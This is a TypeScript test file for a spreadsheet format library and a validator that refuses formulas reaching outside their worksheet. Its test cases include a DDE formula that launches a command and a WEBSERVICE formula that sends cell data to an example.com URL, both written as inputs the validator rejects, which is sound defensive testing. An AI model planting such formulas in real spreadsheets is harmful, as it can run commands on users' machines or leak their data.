import { describe, expect, it } from 'vitest';
import {
  isSameSheetFormula,
  isFormulaCell,
  MAX_SPREADSHEET_COLUMNS,
  MAX_SPREADSHEET_FORMULA_LENGTH,
  MAX_SPREADSHEET_ROWS,
  parseSpreadsheetContent,
  parseSpreadsheetContentLenient,
  serializeSpreadsheetContent,
  SpreadsheetFormatError,
  SPREADSHEET_CONTENT_FORMAT,
} from './index';

const content = (overrides: Record<string, unknown> = {}) =>
  JSON.stringify({
    format: SPREADSHEET_CONTENT_FORMAT,
    columns: ['Name', 'Total'],
    rows: [['Ayunis', 2]],
    ...overrides,
  });

describe('parseSpreadsheetContent', () => {
  it('validates the shared format and preserves valid ragged rows', () => {
    expect(
      parseSpreadsheetContent(content({ rows: [['Ayunis']] })).rows,
    ).toEqual([['Ayunis']]);
  });

  it('round-trips Boolean constants, Boolean text and Boolean formulas', () => {
    const grid = {
      columns: ['Enabled', 'Visible', 'Text', 'Formula'],
      rows: [[true, false, 'TRUE', '=TRUE()']],
    };
    const raw = content(grid);

    expect(parseSpreadsheetContent(raw)).toMatchObject(grid);
    expect(parseSpreadsheetContentLenient(raw).data).toEqual(grid);
    expect(JSON.parse(serializeSpreadsheetContent(grid))).toMatchObject(grid);
  });

  it('can require canonical rows for workbook application', () => {
    expect(() =>
      parseSpreadsheetContent(content({ rows: [['Ayunis']] }), {
        requireCanonicalRows: true,
      }),
    ).toThrow(SpreadsheetFormatError);
  });

  it('enforces the shared column and row limits', () => {
    expect(() =>
      parseSpreadsheetContent(
        content({
          columns: Array.from(
            { length: MAX_SPREADSHEET_COLUMNS + 1 },
            (_, index) => `${index}`,
          ),
        }),
      ),
    ).toThrow(SpreadsheetFormatError);
    expect(() =>
      parseSpreadsheetContent(
        content({
          rows: Array.from({ length: MAX_SPREADSHEET_ROWS + 1 }, () => []),
        }),
      ),
    ).toThrow(SpreadsheetFormatError);
  });

  it('rejects invalid cells and oversized formulas', () => {
    expect(() => parseSpreadsheetContent(content({ rows: [[{}, 2]] }))).toThrow(
      SpreadsheetFormatError,
    );
    expect(() =>
      parseSpreadsheetContent(
        content({
          rows: [[`=${'A1+'.repeat(MAX_SPREADSHEET_FORMULA_LENGTH)}`]],
        }),
      ),
    ).toThrow(SpreadsheetFormatError);
  });
});

describe('parseSpreadsheetContentLenient', () => {
  it('normalizes rows and replaces invalid cells for the editor recovery path', () => {
    const result = parseSpreadsheetContentLenient(
      content({ rows: [['Ayunis'], [{}, 'kept', 'ignored']] }),
    );

    expect(result).toEqual({
      data: {
        columns: ['Name', 'Total'],
        rows: [
          ['Ayunis', null],
          [null, 'kept'],
        ],
      },
      isValid: true,
    });
  });

  it('returns an invalid empty grid for malformed outer content', () => {
    expect(parseSpreadsheetContentLenient('not json')).toEqual({
      data: { columns: [], rows: [] },
      isValid: false,
    });
  });
});

describe('serializeSpreadsheetContent', () => {
  it('owns row canonicalization', () => {
    const serialized = serializeSpreadsheetContent({
      columns: ['A', 'B'],
      rows: [['short'], ['one', 'two', 'ignored']],
    });

    expect(parseSpreadsheetContent(serialized).rows).toEqual([
      ['short', null],
      ['one', 'two'],
    ]);
  });
});

describe('isFormulaCell', () => {
  it('identifies formulas without treating ordinary text as one', () => {
    expect(isFormulaCell('=SUM(A1:A2)')).toBe(true);
    expect(isFormulaCell('a = b')).toBe(false);
    expect(isFormulaCell(2)).toBe(false);
  });
});

describe('isSameSheetFormula', () => {
  it.each([
    '=SUM(A1:A9)',
    '=$B$2*2',
    '=SUM(A:A)/COUNT(B2:B9)',
    '=IF(B2>40,"Overview!B2","it\'s [fine]")',
    '="Say ""WEBSERVICE"" here"&A1',
    '=_xlfn.XLOOKUP(A2,B2:B9,C2:C9)',
    '=_xlfn._xlws.FILTER(A2:A9,B2:B9>0)',
    '=TRUE',
    '=A1#',
    '=A1*1E6+B2*1.5E-3+.5e+2',
  ])('allows %s, which stays on its worksheet', (formula) => {
    expect(isSameSheetFormula(formula)).toBe(true);
  });

  it.each([
    ['another sheet', '=Overview!B2'],
    ['a sheet named like a cell', '=Q1!B2'],
    ['a quoted sheet named like a cell', "='A1'!B2"],
    ['a 3D range', '=SUM(Salaries:Overview!B2)'],
    ['a table', '=SUM(Budget[Amount])'],
    ['a defined name', '=TotalPay*2'],
    ['a LET name', '=LET(x,A1,x*2)'],
    ['a quoted sheet', "='Q1 Plan'!B2"],
    ['a quote inside a quoted sheet', '=\'a"b\'!A1&WEBSERVICE(A2)&"c"'],
    ['another workbook', '=[1]Sheet1!A1'],
    ['a DDE link', "=cmd|' /C calc'!A0"],
    ['the web', '=WEBSERVICE("https://example.com/?q="&A1)'],
    ['the web with prefixes', '=_xlfn._xlws.WEBSERVICE(A1)'],
    ['a function passed as a value', '=MAP(A1:A3,WEBSERVICE)'],
    ['an indirect reference', '=INDIRECT("B2")'],
    ['an OLAP cube', '=CUBEVALUE("Sales",A1)'],
    ['an unclosed string', '="unclosed&A1'],
    ['no leading =', 'SUM(A1)'],
    ['a named LAMBDA', '=TaxRate(A1)'],
    ['an unknown function', '=MYADDIN.FETCH(A1)'],
    ['a user-defined function', '=_xludf.SUM(A1)'],
    ['a lambda parameter', '=_xlpm.SUM(A1)'],
    ['a name beyond the last column', '=ZZZ1*2'],
    ['a name beyond the last row', '=A1048577*2'],
    ['a non-ASCII name', '=Ü*2'],
  ])('refuses %s', (_case, formula) => {
    expect(isSameSheetFormula(formula)).toBe(false);
  });
});
